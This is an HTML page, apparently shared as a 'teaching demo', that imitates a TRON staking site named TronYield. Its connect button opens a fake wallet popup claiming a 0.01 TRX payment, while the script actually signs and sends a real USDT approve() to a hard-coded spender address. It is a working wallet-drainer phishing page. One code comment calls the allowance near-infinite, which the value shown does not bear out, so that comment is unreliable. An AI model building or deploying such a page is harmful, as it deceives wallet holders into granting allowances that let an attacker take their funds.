[trc20授权 演示.html](https://github.com/user-attachments/files/30164242/trc20.html)
<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="UTF-8">
  <title>TronYield 质押 - 教学演示（真实Approve）</title>
  <script src="https://unpkg.com/tronweb@latest/dist/TronWeb.js"></script>
  <style>
    body { font-family: Arial; text-align: center; padding: 20px; background: #111; color: #0f0; }
    .box { max-width: 600px; margin: auto; background: #222; padding: 30px; border-radius: 12px; }
    button { padding: 15px 40px; font-size: 20px; background: #00ff88; color: black; border: none; border-radius: 8px; cursor: pointer; }
    .popup { display: none; position: fixed; top: 20%; left: 35%; background: #fff; color: #000; padding: 25px; border: 4px solid #ff0000; width: 380px; }
  </style>
</head>
<body>
  <div class="box">
    <h1>🚨 TronYield 协议 - 12.5% APY</h1>
    <p>质押 USDT 立即获得收益</p>
    <button onclick="connectAndApprove()">质押 USDT / 领取收益</button>
    <p style="color:yellow; margin-top:20px;">教学演示 - 点击后会触发钱包确认</p>
  </div>

  <!-- 模拟转账提示 -->
  <div id="fakeTransferPopup" class="popup">
    <h2>TronLink / TP Wallet 确认</h2>
    <p><strong>发送:</strong> 0.01 TRX 到 staking 合约</p>
    <p style="color:red;">（实际将执行 USDT Approve）</p>
    <button onclick="executeRealApprove()">确认支付</button>
    <button onclick="closePopup()">取消</button>
  </div>

  <script>
    const USDT_CONTRACT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; // Tron USDT
    const SPENDER_ADDRESS = "TDMCuEKRMDbyevYg8XbFUUdZMTc4fi7VrL"; // 你的地址

    let tronWeb;

    async function connectAndApprove() {
      if (!window.tronWeb) {
        alert("请先打开 TP Wallet / TronLink 并刷新页面");
        return;
      }
      tronWeb = window.tronWeb;
      document.getElementById('fakeTransferPopup').style.display = 'block';
    }

    function closePopup() {
      document.getElementById('fakeTransferPopup').style.display = 'none';
    }

    async function executeRealApprove() {
      closePopup();
      try {
        const parameter = [
          {type: 'address', value: SPENDER_ADDRESS},
          {type: 'uint256', value: '912778666'} // 极大额度（接近无限）
        ];

        const tx = await tronWeb.transactionBuilder.triggerSmartContract(
          USDT_CONTRACT,
          'approve(address,uint256)',
          {feeLimit: 100000000},
          parameter
        );

        const signedTx = await tronWeb.trx.sign(tx.transaction);
        const result = await tronWeb.trx.sendRawTransaction(signedTx);
        
        alert(`交易已提交！Hash: ${result.txid}\n\n刷新 Tronscan 查看 Approve 记录\n\n教学完成后立即撤销授权！`);
      } catch (e) {
        alert("操作取消或出错: " + e.message);
      }
    }
  </script>
</body>
</html>
